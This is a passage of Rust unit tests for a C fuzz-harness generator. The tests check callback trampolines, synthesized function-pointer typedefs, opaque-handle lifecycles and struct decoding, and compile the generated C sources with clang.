                 static int _bhf_cb_trampoline(void *u, int n) { (void)u; (void)n; return 0; }"
                    .to_owned(),
            ),
            decl: "cb_t cb = (cb_t)_bhf_cb_trampoline".to_owned(),
            arg: "cb".to_owned(),
            c_type: "cb_t".to_owned(),
            free: None,
        };
        let support = strip_redundant_callback_typedef(param).support.unwrap();
        // The header already declares cb_t — our redefining typedef is dropped, but
        // the trampoline definition (referenced by the cast decl) is kept.
        assert!(!support.contains("typedef"), "typedef dropped: {support}");
        assert!(
            support.contains("static int _bhf_cb_trampoline(void *u, int n)"),
            "trampoline kept: {support}"
        );

        // A non-callback support (no leading `typedef `) is returned unchanged.
        let other = CParamEmission {
            support: Some("static char buf[8];".to_owned()),
            decl: "char *p = buf".to_owned(),
            arg: "p".to_owned(),
            c_type: "char *".to_owned(),
            free: None,
        };
        assert_eq!(
            strip_redundant_callback_typedef(other).support.as_deref(),
            Some("static char buf[8];")
        );
    }

    #[test]
    fn strip_redundant_callback_typedef_keeps_synthesized_inline_typedef() {
        // An INLINE (anonymous) function-pointer param — `void (*cb)(const char*,
        // int, void*)` — has no project typedef behind it; the only declaration of
        // the decl type `_bhf_cb_<name>` is the synthesized `typedef …;` line. The
        // included header CANNOT supply it, so stripping the typedef would leave the
        // decl referencing an undeclared `_bhf_cb_*` type (md4c md_html). It must be
        // KEPT even when the target's header is included.
        let param = CParamEmission {
            support: Some(
                "typedef void (*_bhf_cb_process_output)(const char*, int, void*);\n\
                 static void _bhf_process_output_trampoline(const char* a, int b, void* c) \
                 { (void)a; (void)b; (void)c; }"
                    .to_owned(),
            ),
            decl: "_bhf_cb_process_output process_output = \
                   (_bhf_cb_process_output)_bhf_process_output_trampoline"
                .to_owned(),
            arg: "process_output".to_owned(),
            c_type: "_bhf_cb_process_output".to_owned(),
            free: None,
        };
        let support = strip_redundant_callback_typedef(param).support.unwrap();
        assert!(
            support.contains("typedef void (*_bhf_cb_process_output)"),
            "synthesized inline typedef must be kept: {support}"
        );
        assert!(
            support.contains("static void _bhf_process_output_trampoline("),
            "trampoline definition kept: {support}"
        );
    }

    #[test]
    fn generate_c_direct_harness_emits_callback_trampoline() {
        let (_work_guard, work) = temp_dir("emit-callback");
        let header = work.join("target.h");
        let header_source = r#"
            typedef int (*visit_cb)(void *opaque, const char *name);
            int walk(visit_cb cb, void *opaque);
        "#;
        fs::write(&header, header_source).unwrap();
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let out = work.join("harness");
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-CCB".to_owned(),
            output_dir: out,
            source_path: header.clone(),
            target: cfunction("walk"),
            params: vec![
                CParameter {
                    name: "cb".to_owned(),
                    c_type: "visit_cb".to_owned(),
                },
                CParameter {
                    name: "opaque".to_owned(),
                    c_type: "void *".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: vec!["target.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime,
            type_defs: vec![defs],
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(main.contains("static int _bhf_cb_trampoline(void *opaque, const char *name)"));
        assert!(main.contains("visit_cb cb = (visit_cb)_bhf_cb_trampoline;"));
        assert!(main.contains("int R = walk(cb, opaque);"));
        assert!(main.contains("free(opaque);"));

        if Command::new("clang").arg("--version").output().is_err() {
            eprintln!("skipping generated C callback harness compile: clang not on PATH");
            return;
        }
        let obj = work.join("callback_main.o");
        let output = Command::new("clang")
            .arg("-std=c99")
            .arg("-I")
            .arg(&work)
            .arg("-I")
            .arg(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../c_runtime"))
            .arg("-c")
            .arg(&result.main_c)
            .arg("-o")
            .arg(&obj)
            .output()
            .expect("spawn clang");
        assert!(
            output.status.success(),
            "clang failed\nstdout:\n{}\nstderr:\n{}\nmain.c:\n{}",
            String::from_utf8_lossy(&output.stdout),
            String::from_utf8_lossy(&output.stderr),
            main
        );
    }

    #[test]
    fn generate_c_direct_harness_emits_inline_callback_typedef_when_header_included() {
        // md4c's `md_html` takes an INLINE (anonymous) function-pointer param:
        // `void (*process_output)(const char*, unsigned, void*)`. There is no
        // project typedef for it, so the harness must emit BOTH the synthesized
        // `_bhf_cb_process_output` typedef AND the trampoline definition — even
        // though the target's header is included (`target_declared_in_header:
        // true`). Previously the typedef was stripped as "redundant", leaving
        // `_bhf_cb_process_output` undeclared (failed_build).
        let (_work_guard, work) = temp_dir("emit-inline-callback");
        let header = work.join("target.h");
        let header_source = r#"
            int md_html(const char* input, unsigned input_size,
                        void (*process_output)(const char*, unsigned, void*),
                        void* userdata);
        "#;
        fs::write(&header, header_source).unwrap();
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let out = work.join("harness");
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-CICB".to_owned(),
            output_dir: out,
            source_path: header.clone(),
            target: cfunction("md_html"),
            params: vec![
                CParameter {
                    name: "input".to_owned(),
                    c_type: "const char *".to_owned(),
                },
                CParameter {
                    name: "input_size".to_owned(),
                    c_type: "unsigned".to_owned(),
                },
                CParameter {
                    name: "process_output".to_owned(),
                    c_type: "void (*)(const char *, unsigned, void *)".to_owned(),
                },
                CParameter {
                    name: "userdata".to_owned(),
                    c_type: "void *".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: vec!["target.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime,
            type_defs: vec![defs],
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("typedef void (*_bhf_cb_process_output)"),
            "synthesized inline callback typedef must be emitted:\n{main}"
        );
        assert!(
            main.contains("_bhf_cb_process_output process_output = (_bhf_cb_process_output)"),
            "callback decl references the synthesized typedef:\n{main}"
        );

        if Command::new("clang").arg("--version").output().is_err() {
            eprintln!("skipping inline callback harness compile: clang not on PATH");
            return;
        }
        let obj = work.join("inline_callback_main.o");
        let output = Command::new("clang")
            .arg("-std=c99")
            .arg("-I")
            .arg(&work)
            .arg("-I")
            .arg(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../c_runtime"))
            .arg("-c")
            .arg(&result.main_c)
            .arg("-o")
            .arg(&obj)
            .output()
            .expect("spawn clang");
        assert!(
            output.status.success(),
            "clang failed\nstderr:\n{}\nmain.c:\n{}",
            String::from_utf8_lossy(&output.stderr),
            main
        );
    }

    /// Shared driver for the callback struct-field / variadic compile fixtures:
    /// generate a direct C harness for `target` over `header_source`, assert the
    /// expected substrings appear in the emitted main.c, then (when clang is on
    /// PATH) compile it to prove the emitted source builds.
    fn assert_callback_harness_compiles(
        case: &str,
        header_source: &str,
        target: &str,
        params: Vec<CParameter>,
        expect_substrings: &[&str],
    ) {
        let (_work_guard, work) = temp_dir(case);
        let header = work.join("target.h");
        fs::write(&header, header_source).unwrap();
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let out = work.join("harness");
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: format!("H-{case}"),
            output_dir: out,
            source_path: header.clone(),
            target: cfunction(target),
            params,
            return_type: "int".to_owned(),
            target_includes: vec!["target.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime,
            type_defs: vec![defs],
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        for needle in expect_substrings {
            assert!(
                main.contains(needle),
                "expected {needle:?} in emitted harness:\n{main}"
            );
        }

        if Command::new("clang").arg("--version").output().is_err() {
            eprintln!("skipping {case} callback harness compile: clang not on PATH");
            return;
        }
        let obj = work.join(format!("{case}.o"));
        let output = Command::new("clang")
            .arg("-std=c99")
            .arg("-I")
            .arg(&work)
            .arg("-I")
            .arg(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../c_runtime"))
            .arg("-c")
            .arg(&result.main_c)
            .arg("-o")
            .arg(&obj)
            .output()
            .expect("spawn clang");
        assert!(
            output.status.success(),
            "clang failed for {case}\nstderr:\n{}\nmain.c:\n{}",
            String::from_utf8_lossy(&output.stderr),
            main
        );
    }

    #[test]
    fn generate_c_direct_harness_fills_callback_array_struct_field() {
        // §27.3: a struct with a callback ARRAY field — `void (*handlers[N])(int)`,
        // a dispatch table — must have every slot populated with a no-op trampoline
        // (not left NULL / assigned to a non-assignable array lvalue) so the
        // synthesised struct is safe to pass and its handlers are callable.
        assert_callback_harness_compiles(
            "CBARR",
            "struct dispatch { void (*handlers[4])(int); int n; };\n\
             int run_dispatch(const struct dispatch *d);\n",
            "run_dispatch",
            vec![CParameter {
                name: "d".to_owned(),
                c_type: "const struct dispatch *".to_owned(),
            }],
            // The array is filled with a cast trampoline in a bounded loop.
            &[".handlers[", "(void (*)(int))", "_handlers_trampoline"],
        );
    }

    #[test]
    fn generate_c_direct_harness_fills_inline_callback_struct_field() {
        // §27.9: a struct with an INLINE (non-typedef) function-pointer field —
        // `int (*cmp)(const void *, const void *)`, a comparator slot — must be
        // assigned a matching no-op trampoline instead of being dropped/zeroed.
        assert_callback_harness_compiles(
            "CBINLINE",
            "struct ops { int (*cmp)(const void *, const void *); int x; };\n\
             int run_ops(const struct ops *o);\n",
            "run_ops",
            vec![CParameter {
                name: "o".to_owned(),
                c_type: "const struct ops *".to_owned(),
            }],
            &[".cmp = ", "_cmp_trampoline"],
        );
    }

    #[test]
    fn generate_c_direct_harness_drives_variadic_callback_param() {
        // §27.3: a VARIADIC callback typedef param — `typedef void (*log_fn)(int,
        // ...)`, a logging sink — gets a trampoline whose prototype keeps the `...`
        // verbatim (a no-op stub that ignores the varargs), so the target builds and
        // is callable rather than being skipped as unsatisfiable.
        assert_callback_harness_compiles(
            "CBVARIADIC",
            "typedef void (*log_fn)(int level, ...);\n\
             int run_logger(log_fn fn, const unsigned char *data, unsigned len);\n",
            "run_logger",
            vec![
                CParameter {
                    name: "fn".to_owned(),
                    c_type: "log_fn".to_owned(),
                },
                CParameter {
                    name: "data".to_owned(),
                    c_type: "const unsigned char *".to_owned(),
                },
                CParameter {
                    name: "len".to_owned(),
                    c_type: "unsigned".to_owned(),
                },
            ],
            &[
                "_bhf_fn_trampoline(int level, ...)",
                "(log_fn)_bhf_fn_trampoline",
            ],
        );
    }

    #[test]
    fn generate_c_direct_harness_emits_trampoline_for_pointer_returning_funcptr_param() {
        // json.h's `json_parse_ex` takes a POINTER-RETURNING inline funcptr param:
        // `void *(*alloc_func_ptr)(void *, size_t)`. Previously the param decoder
        // spliced a `= calloc(...)` buffer initializer into the MIDDLE of the
        // funcptr declarator (`void * (*alloc_func_ptr)(void = calloc(...)`) — a
        // syntax error that failed the build. It must instead synthesize a typedef
        // + a no-op trampoline returning NULL and pass that as a single argument.
        let (_work_guard, work) = temp_dir("emit-ptr-ret-funcptr");
        let header = work.join("target.h");
        let header_source = r#"
            void *json_parse_ex(const void *src, unsigned src_size,
                                void *(*alloc_func_ptr)(void *, unsigned),
                                void *user_data);
        "#;
        fs::write(&header, header_source).unwrap();
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let out = work.join("harness");
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-CJPE".to_owned(),
            output_dir: out,
            source_path: header.clone(),
            target: cfunction("json_parse_ex"),
            params: vec![
                CParameter {
                    name: "src".to_owned(),
                    c_type: "const void *".to_owned(),
                },
                CParameter {
                    name: "src_size".to_owned(),
                    c_type: "unsigned".to_owned(),
                },
                // Canonical model the c_parser now produces for the funcptr.
                CParameter {
                    name: "alloc_func_ptr".to_owned(),
                    c_type: "void * (*)(void *, unsigned)".to_owned(),
                },
                CParameter {
                    name: "user_data".to_owned(),
                    c_type: "void *".to_owned(),
                },
            ],
            return_type: "void *".to_owned(),
            target_includes: vec!["target.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime,
            type_defs: vec![defs],
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        // A pointer-returning trampoline + the synthesized typedef.
        assert!(
            main.contains("typedef void * (*_bhf_cb_alloc_func_ptr)(void *, unsigned)"),
            "synthesized funcptr typedef must be emitted:\n{main}"
        );
        assert!(
            main.contains("static void * _bhf_alloc_func_ptr_trampoline("),
            "no-op trampoline returning a pointer must be emitted:\n{main}"
        );
        assert!(
            main.contains(
                "_bhf_cb_alloc_func_ptr alloc_func_ptr = (_bhf_cb_alloc_func_ptr)\
                 _bhf_alloc_func_ptr_trampoline"
            ),
            "funcptr param decl assigns the trampoline:\n{main}"
        );
        // The broken splice must be gone: no calloc into the declarator, no leaked
        // `(*alloc_func_ptr)(` declarator at the call site / decl.
        assert!(
            !main.contains("(*alloc_func_ptr)("),
            "the funcptr declarator must not leak into the harness body:\n{main}"
        );

        if Command::new("clang").arg("--version").output().is_err() {
            eprintln!("skipping ptr-returning funcptr harness compile: clang not on PATH");
            return;
        }
        let obj = work.join("ptr_ret_funcptr_main.o");
        let output = Command::new("clang")
            .arg("-std=c99")
            .arg("-I")
            .arg(&work)
            .arg("-I")
            .arg(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../c_runtime"))
            .arg("-c")
            .arg(&result.main_c)
            .arg("-o")
            .arg(&obj)
            .output()
            .expect("spawn clang");
        assert!(
            output.status.success(),
            "clang failed\nstderr:\n{}\nmain.c:\n{}",
            String::from_utf8_lossy(&output.stderr),
            main
        );
    }

    #[test]
    fn recover_leaked_funcptr_param_rebuilds_canonical_model() {
        // Defensive net: a parse that leaks the declarator into the name
        // (`(*cb)(args)`, c_type collapsed to the bare return type) is rebuilt into
        // the canonical funcptr model so it routes through the trampoline path.
        let (name, ty) = crate::c_decoders::recover_leaked_funcptr_param(
            "(*alloc_func_ptr)(void *user_data, size_t size)",
            "void *",
        )
        .expect("leaked funcptr name is recovered");
        assert_eq!(name, "alloc_func_ptr");
        assert_eq!(ty, "void * (*)(void *user_data, size_t size)");

        // An ordinary identifier name is left alone (no false positives).
        assert!(crate::c_decoders::recover_leaked_funcptr_param("user_data", "void *").is_none());
        assert!(crate::c_decoders::recover_leaked_funcptr_param("n", "int").is_none());
    }

    #[test]
    fn generate_c_direct_harness_rejects_unsupported_param_type() {
        let (_out_guard, out) = temp_dir("emit-unsupported");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C003".to_owned(),
            output_dir: out,
            source_path: PathBuf::from("/tmp/y.c"),
            target: cfunction("f"),
            params: vec![CParameter {
                name: "p".to_owned(),
                c_type: "struct foo *".to_owned(),
            }],
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let err = generate_c_direct_harness(args).unwrap_err();
        assert!(matches!(err, HarnessGenError::UnsupportedParamType(_)));
    }

    #[test]
    fn generate_c_direct_harness_force_drives_rejected_param_best_effort() {
        // Same opaque `struct foo *` that `..._rejects_unsupported_param_type`
        // proves is skipped WITHOUT force. Under `force: true` the parameter gets
        // a best-effort compiling driver, so the target is harnessed instead of
        // erroring out `unsupported_params`.
        let (_out_guard, out) = temp_dir("emit-force-opaque");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: true,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-C003F".to_owned(),
            output_dir: out,
            source_path: PathBuf::from("/tmp/y.c"),
            target: cfunction("f"),
            params: vec![CParameter {
                name: "p".to_owned(),
                c_type: "struct foo *".to_owned(),
            }],
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args)
            .expect("force mode must synthesize a best-effort driver, not reject");
        let main = std::fs::read_to_string(&result.main_c).unwrap();
        assert!(
            main.contains("(struct foo *)"),
            "the opaque pointer must be cast from a best-effort buffer:\n{main}"
        );
    }

    /// A target declared by the harness itself (no header names it) whose
    /// parameters or return type are `struct`/`union` tags no header declares:
    /// the tags are declared at file scope before the target's prototype, or
    /// the prototype would declare them in its own scope, as types distinct
    /// from the ones the harness body declares. Newer compilers reject the
    /// call (`incompatible pointer types passing 'struct widget_ctx *' to
    /// parameter of type 'struct widget_ctx *'`).
    #[test]
    fn a_target_prototype_declares_the_tags_it_names_at_file_scope() {
        let clang_ok = std::process::Command::new("clang")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success());
        if !clang_ok {
            eprintln!("skip: clang unavailable");
            return;
        }
        let (_out_guard, out) = temp_dir("emit-force-tag-scope");
        let mut args = direct_args("widget_feed", out.clone());
        args.force = true;
        args.params = vec![
            CParameter {
                name: "ctx".to_owned(),
                c_type: "struct widget_ctx *".to_owned(),
            },
            CParameter {
                name: "n".to_owned(),
                c_type: "size_t".to_owned(),
            },
        ];
        args.return_type = "union widget_word *".to_owned();
        args.target.return_type = "union widget_word *".to_owned();
        args.c_runtime_include = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .expect("c_runtime dir");
        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        let prototype = main
            .find("extern union widget_word * widget_feed(")
            .unwrap_or_else(|| panic!("no prototype in:\n{main}"));
        for tag in ["struct widget_ctx;", "union widget_word;"] {
            assert!(
                main.find(tag).is_some_and(|at| at < prototype),
                "{tag} is not declared before the prototype:\n{main}"
            );
        }
        let check = std::process::Command::new("clang")
            .args([
                "-fsyntax-only",
                "-Werror=incompatible-pointer-types",
                "-Werror=visibility",
                "-I",
            ])
            .arg(result.main_c.parent().unwrap())
            .arg("-I")
            .arg(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../c_runtime"))
            .arg(&result.main_c)
            .output()
            .expect("run clang");
        assert!(
            check.status.success(),
            "{}",
            String::from_utf8_lossy(&check.stderr)
        );
        fs::remove_dir_all(&out).ok();
    }

    /// Every `struct`/`union` tag a prototype's types name, qualifiers,
    /// pointers and function-pointer parameters included, once each; an
    /// `enum` (which C cannot declare without its enumerators) and a plain
    /// typedef name are not tags.
    #[test]
    fn tag_declarations_name_each_struct_and_union_tag_once() {
        assert_eq!(
            tag_declarations([
                "const struct widget_ctx *",
                "int (*)(struct widget_ctx *, union widget_word)",
                "struct  widget_ctx**",
                "enum widget_mode",
                "widget_t *",
                "size_t",
                "volatile union widget_word *",
                "struct widget_list *const *",
            ]),
            vec![
                "struct widget_ctx",
                "union widget_word",
                "struct widget_list",
            ]
        );
        assert!(tag_declarations(["int", "void *"]).is_empty());
    }

    #[test]
    fn generate_c_direct_harness_skips_incomplete_opaque_handle_with_inplace_lifecycle() {
        // GAP #6 (tidwall/hashmap.c): an opaque `struct foo *` whose body is NOT
        // visible to the harness (no `struct foo {...}` in any included header /
        // type def — its definition lives only in a non-included `.c`) cannot be
        // stack-allocated for an in-place / destructor-only lifecycle: the
        // declaration would be an illegal "variable has incomplete type". Since the
        // constructor is in-place (not a returning constructor), there is nothing to
        // synthesize, so the target is cleanly SKIPPED (UnsupportedParamType) instead
        // of emitting un-compilable code that fails the build.
        let (_out_guard, out) = temp_dir("emit-lifecycle-incomplete");
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: vec![CHandleLifecycle {
                handle_type: "struct foo".to_owned(),
                init: Some("foo_initialize".to_owned()),
                delete: Some("foo_delete".to_owned()),
                init_returns_handle: false,
                init_args: vec![],
            }],
            drive_plan: None,
            harness_id: "H-C00L".to_owned(),
            output_dir: out,
            source_path: PathBuf::from("/tmp/foo.c"),
            target: cfunction("foo_run"),
            params: vec![
                CParameter {
                    name: "f".to_owned(),
                    c_type: "struct foo *".to_owned(),
                },
                CParameter {
                    name: "n".to_owned(),
                    c_type: "int".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: Vec::new(),
            target_includes_dirs: Vec::new(),
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let err = generate_c_direct_harness(args).unwrap_err();
        match err {
            HarnessGenError::UnsupportedParamType(reason) => {
                assert!(
                    reason.contains("incomplete in the harness"),
                    "skip reason should name the incomplete-type cause: {reason}"
                );
            }
            other => panic!("expected UnsupportedParamType skip, got {other:?}"),
        }
    }

    #[test]
    fn generate_c_direct_harness_builds_lifecycle_handle_complete_in_header() {
        // Regression guard for GAP #6: a handle whose struct IS fully defined in a
        // header the harness includes must NOT be over-skipped — the completeness
        // oracle lists it, so the harness is generated and COMPILES. (A complete
        // struct resolves to a concrete shape and is driven through field synthesis;
        // the point of this guard is that a header-complete lifecycle target still
        // produces a buildable harness rather than a spurious skip.)
        let (_work_guard, work) = temp_dir("emit-lifecycle-complete");
        let header = work.join("box.h");
        let header_source = r#"
            #include <stddef.h>
            struct box { int a; int b; };
            void box_init(struct box *b);
            void box_destroy(struct box *b);
            int box_run(struct box *b, int n);
        "#;
        fs::write(&header, header_source).unwrap();
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: vec![CHandleLifecycle {
                handle_type: "struct box".to_owned(),
                init: Some("box_init".to_owned()),
                delete: Some("box_destroy".to_owned()),
                init_returns_handle: false,
                init_args: vec![],
            }],
            drive_plan: None,
            harness_id: "H-C0BX".to_owned(),
            output_dir: work.join("harness"),
            source_path: header.clone(),
            target: cfunction("box_run"),
            params: vec![
                CParameter {
                    name: "b".to_owned(),
                    c_type: "struct box *".to_owned(),
                },
                CParameter {
                    name: "n".to_owned(),
                    c_type: "int".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: vec!["box.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime,
            type_defs: vec![defs],
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).expect("header-complete handle is buildable");
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(main.contains("int R = box_run(b, n);"), "{main}");

        if Command::new("clang").arg("--version").output().is_err() {
            eprintln!("skipping header-complete lifecycle harness compile: clang not on PATH");
            return;
        }
        let obj = work.join("box_main.o");
        let output = Command::new("clang")
            .arg("-std=c99")
            .arg("-I")
            .arg(&work)
            .arg("-I")
            .arg(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../c_runtime"))
            .arg("-c")
            .arg(&result.main_c)
            .arg("-o")
            .arg(&obj)
            .output()
            .expect("spawn clang");
        assert!(
            output.status.success(),
            "clang failed\nstderr:\n{}\nmain.c:\n{}",
            String::from_utf8_lossy(&output.stderr),
            main
        );
    }

    #[test]
    fn generate_c_direct_harness_constructs_handle_via_returning_constructor() {
        // `gizmo_t *gizmo_new(void)` returns the opaque handle; the harness must
        // build it from the return value, pass it by value, and free it
        // directly — then compile cleanly against the header.
        let (_work_guard, work) = temp_dir("emit-lifecycle-returning");
        let header = work.join("gizmo.h");
        fs::write(
            &header,
            r#"
                #include <stddef.h>
                typedef struct gizmo gizmo_t;
                gizmo_t *gizmo_new(void);
                void gizmo_free(gizmo_t *g);
                int gizmo_process(gizmo_t *g, int n);
            "#,
        )
        .unwrap();
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: vec![CHandleLifecycle {
                handle_type: "gizmo_t".to_owned(),
                init: Some("gizmo_new".to_owned()),
                delete: Some("gizmo_free".to_owned()),
                init_returns_handle: true,
                init_args: vec![],
            }],
            drive_plan: None,
            harness_id: "H-C0RC".to_owned(),
            output_dir: work.join("harness"),
            source_path: header.clone(),
            target: cfunction("gizmo_process"),
            params: vec![
                CParameter {
                    name: "g".to_owned(),
                    c_type: "gizmo_t *".to_owned(),
                },
                CParameter {
                    name: "n".to_owned(),
                    c_type: "int".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: vec!["gizmo.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime,
            type_defs: Vec::new(),
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(main.contains("g = gizmo_new()"), "{main}");
        assert!(main.contains("int R = gizmo_process(g, n);"), "{main}");
        assert!(main.contains("gizmo_free(g)"), "{main}");
        assert!(!main.contains("_bhf_lc_g"), "no stack storage: {main}");
        // The handle must be passed by value (`gizmo_process(g, n)`), never by
        // address. Match `&g` only as a COMPLETE identifier reference (the next
        // char is not an identifier char) so it doesn't false-match the coverage
        // runtime's own `&bhf_*` symbols (e.g. `&bhf_cmpp_open`).
        let passes_handle_by_ref = main.match_indices("&g").any(|(i, _)| {
            main[i + 2..]
                .chars()
                .next()
                .is_none_or(|c| !c.is_alphanumeric() && c != '_')
        });
        assert!(!passes_handle_by_ref, "handle passed by value: {main}");

        if Command::new("clang").arg("--version").output().is_err() {
            eprintln!("skipping returning-constructor harness compile: clang not on PATH");
            return;
        }
        let obj = work.join("main.o");
        let output = Command::new("clang")
            .arg("-std=c99")
            .arg("-I")
            .arg(&work)
            .arg("-I")
            .arg(PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../c_runtime"))
            .arg("-c")
            .arg(&result.main_c)
            .arg("-o")
            .arg(&obj)
            .output()
            .expect("spawn clang");
        assert!(
            output.status.success(),
            "clang failed\nstderr:\n{}\nmain.c:\n{}",
            String::from_utf8_lossy(&output.stderr),
            main
        );
    }

    #[test]
    fn void_return_via_export_macro_is_not_captured() {
        assert!(c_return_is_void("void"));
        assert!(c_return_is_void("  void "));
        assert!(c_return_is_void("YAML_DECLARE(void)"));
        assert!(c_return_is_void("MZ_API( void )"));
        assert!(!c_return_is_void("int"));
        assert!(!c_return_is_void("YAML_DECLARE(int)"));
        assert!(!c_return_is_void("void *"));
    }

    #[test]
    fn generate_c_direct_harness_compiles_struct_enum_array_decoder() {
        let (_work_guard, work) = temp_dir("emit-struct-compile");
        let header = work.join("target.h");
        let header_source = r#"
            #include <stddef.h>
            enum mode { MODE_A, MODE_B };
            struct config {
                int count;
                const char *name;
                enum mode mode;
                char tag[4];
            };
            int run(struct config cfg, struct config *out);
        "#;
        fs::write(&header, header_source).unwrap();
        let defs = c_parser::parse_c_type_defs(header_source).unwrap();
        let out = work.join("harness");
        let runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .unwrap();
        let args = GenerateCDirectArgs {
            environment: None,
            decoder_limits: Default::default(),
            force: false,
            lifecycle: Vec::new(),
            drive_plan: None,
            harness_id: "H-CSTRUCT".to_owned(),
            output_dir: out,
            source_path: header.clone(),
            target: cfunction("run"),
            params: vec![
                CParameter {
                    name: "cfg".to_owned(),
                    c_type: "struct config".to_owned(),
                },
                CParameter {
                    name: "out".to_owned(),
                    c_type: "struct config *".to_owned(),
                },
            ],
            return_type: "int".to_owned(),
            target_includes: vec!["target.h".to_owned()],
            target_includes_dirs: vec![work.clone()],
            target_sources: Vec::new(),
            compile_flags: Vec::new(),
            target_declared_in_header: true,
            c_runtime_include: runtime,
            type_defs: vec![defs],
            result_cleanup: None,
        };

        let result = generate_c_direct_harness(args).unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        assert!(main.contains("struct config cfg"));
        assert!(main.contains("cfg.count = bhf_i32(&Cur)"));
        assert!(main.contains("cfg.name = bhf_c_string(&Cur, 256)"));
        assert!(main.contains("cfg.mode = (enum mode)MODE_A"));
